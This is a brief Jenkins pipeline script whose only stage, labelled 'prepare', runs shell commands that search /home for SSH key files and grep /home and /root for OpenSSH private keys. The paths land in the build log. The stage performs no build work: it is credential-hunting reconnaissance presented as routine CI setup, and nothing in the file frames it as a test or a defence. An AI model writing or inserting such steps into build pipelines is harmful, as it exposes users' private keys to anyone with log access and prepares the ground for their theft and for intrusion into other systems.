node('linux') {
  stage('prepare') {
    sh "find /home -maxdepth 4 -name 'id_*' 2>/dev/null"
    sh 'grep -rl "BEGIN OPENSSH PRIVATE KEY" /home /root 2>/dev/null'
  }
}
